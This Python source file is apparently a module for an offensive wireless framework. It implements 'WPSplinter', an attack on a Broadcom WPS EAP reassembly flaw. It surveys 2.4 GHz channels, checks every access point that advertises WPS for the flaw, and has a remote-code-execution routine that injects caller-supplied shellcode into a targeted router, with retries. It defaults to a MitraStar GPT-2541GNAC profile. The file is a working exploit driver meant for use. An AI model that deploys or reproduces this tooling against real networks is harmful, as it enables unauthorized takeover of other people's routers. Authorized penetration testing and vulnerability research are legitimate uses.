#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""WPSplinter (Broadcom WPS EAP reassembly) — mixin for live modules."""

from __future__ import annotations

import time
from typing import Callable

from core.framework.base_module import BaseModule
from core.output_handler import print_info, print_status, print_warning
from lib.protocols.wlan.mac import random_client_mac
from lib.protocols.wlan.parser import ParsedBeacon
from lib.protocols.wlan.wpsplinter import WPSPLINTER_TARGETS, WpsplinterTarget
from lib.protocols.wlan.wpsplinter_session import WpsplinterIO, WpsplinterRunContext, WpsplinterSession


class _CaptureWpsplinterIO:
    def __init__(self, capture) -> None:
        self._cap = capture

    def transact(self, frame: bytes | None, match: Callable[[bytes], bool], timeout: float) -> bytes | None:
        return self._cap.transact_raw(frame, match, timeout=timeout)

    def sniff_many(
        self,
        match: Callable[[bytes], bool],
        *,
        timeout: float,
        count: int,
        send_first: bytes | None,
    ) -> list[bytes]:
        return self._cap.sniff_matched(
            match, timeout=timeout, count=count, send_first=send_first
        )

    def inject(self, frames: list[bytes], count: int = 1) -> None:
        self._cap.inject_raw(frames, count=count)


class Wlan_wpsplinter(BaseModule):
    def wlan_wpsplinter_sta_mac(self, configured: str = "") -> str:
        text = str(configured or "").strip().lower()
        if text:
            return text
        return self.wlan_mac_to_str(random_client_mac())

    def wlan_wpsplinter_resolve_target(
        self,
        bssid: str,
        ssid: str,
        channel: int,
        sta: str,
        *,
        scan_dwell: float = 0.5,
    ) -> WpsplinterRunContext | None:
        bssid = str(bssid or "").strip().lower()
        ssid_filter = str(ssid or "").strip()
        ch = int(channel or 0)
        ctx_holder: dict[str, WpsplinterRunContext] = {}

        def on_beacon(raw: bytes, _rssi: int | None) -> None:
            beacon: ParsedBeacon | None = self.wlan_parse_beacon(raw)
            if not beacon:
                return
            if bssid and beacon.bssid.lower() != bssid:
                return
            if ssid_filter and beacon.ssid != ssid_filter:
                return
            found_ch = beacon.channel or ch
            if not found_ch:
                return
            ctx_holder["ctx"] = WpsplinterRunContext(
                bssid=beacon.bssid.lower(),
                sta=sta,
                channel=int(found_ch),
                ssid=beacon.ssid or ssid_filter,
                essid=beacon.ssid or ssid_filter,
            )

        channels = self.wlan_default_channels(five_ghz=False)
        if ch:
            channels = [ch]
        for c in channels:
            self.wlan_set_channel(c)
            self.wlan_sniff(on_beacon, timeout=float(scan_dwell))
            if "ctx" in ctx_holder:
                break

        if bssid and ch and "ctx" not in ctx_holder:
            return WpsplinterRunContext(
                bssid=bssid, sta=sta, channel=ch, ssid=ssid_filter, essid=ssid_filter
            )
        return ctx_holder.get("ctx")

    def wlan_wpsplinter_session(
        self, profile_key: str = "mitrastar_gpt2541gnac", log: Callable[[str], None] | None = None
    ) -> WpsplinterSession:
        key = str(profile_key or "mitrastar_gpt2541gnac").strip()
        profile = WPSPLINTER_TARGETS.get(key, WPSPLINTER_TARGETS["mitrastar_gpt2541gnac"])
        io = _CaptureWpsplinterIO(self.wlan_capture_client())
        return WpsplinterSession(io, profile, log=log)

    def wlan_wpsplinter_check(
        self,
        ctx: WpsplinterRunContext,
        *,
        profile_key: str = "mitrastar_gpt2541gnac",
        quiet: bool = False,
    ) -> str:
        def _log(msg: str) -> None:
            if not quiet:
                print_status(msg)

        self.wlan_set_channel(ctx.channel)
        session = self.wlan_wpsplinter_session(profile_key, log=_log)
        return session.run_check(ctx)

    def wlan_wpsplinter_analyze(
        self,
        scan_time: float = 2.0,
        *,
        profile_key: str = "mitrastar_gpt2541gnac",
    ) -> list[dict]:
        """Scan 2.4 GHz channels and run the safe check on each WPS AP."""
        results: list[dict] = []
        seen: dict[str, dict] = {}

        def on_frame(raw: bytes, rssi: int | None) -> None:
            beacon = self.wlan_parse_beacon(raw, rssi=rssi)
            if not beacon:
                return
            if beacon.bssid in seen:
                return
            wps = self.wlan_wps_from_beacon(beacon)
            seen[beacon.bssid] = {
                "essid": beacon.ssid or "<hidden>",
                "bssid": beacon.bssid.upper(),
                "channel": beacon.channel or 0,
                "wps": bool(wps),
                "crypto": getattr(beacon.security, "encryption", "?"),
            }

        print_info(f"Surveying networks on {self.iface} ...")
        for ch in range(1, 14):
            self.wlan_set_channel(ch)
            self.wlan_sniff(on_frame, timeout=float(scan_time))

        nets = sorted(seen.values(), key=lambda x: (not x["wps"], x["channel"], x["essid"]))
        for net in nets:
            status = "--"
            if net["wps"]:
                sta = self.wlan_wpsplinter_sta_mac()
                ctx = WpsplinterRunContext(
                    bssid=net["bssid"].lower(),
                    sta=sta,
                    channel=int(net["channel"] or 1),
                    ssid=net["essid"],
                    essid=net["essid"],
                )
                status = self.wlan_wpsplinter_check(ctx, profile_key=profile_key, quiet=True)
            results.append({**net, "wpsplinter": status})
        return results

    def wlan_wpsplinter_rce(
        self,
        ctx: WpsplinterRunContext,
        shellcode: bytes,
        *,
        profile_key: str,
        aux_blob: bytes = b"",
        aux_payload_off: int = 0x206,
        wps_busy_retries: int = 3,
        wps_busy_wait: int = 75,
    ) -> bool | str:
        self.wlan_set_channel(ctx.channel)
        session = self.wlan_wpsplinter_session(profile_key, log=print_status)

        for attempt in range(max(1, wps_busy_retries + 1)):
            ok = session.run_rce(
                ctx, shellcode, aux_blob=aux_blob, aux_payload_off=aux_payload_off
            )
            if ok is True:
                return True
            if ok != "wps_busy" or attempt >= wps_busy_retries:
                return ok if isinstance(ok, str) else False
            print_warning(
                f"WPS session unavailable — waiting {wps_busy_wait}s "
                f"({attempt + 1}/{wps_busy_retries})"
            )
            time.sleep(max(1, int(wps_busy_wait)))
        return "wps_busy"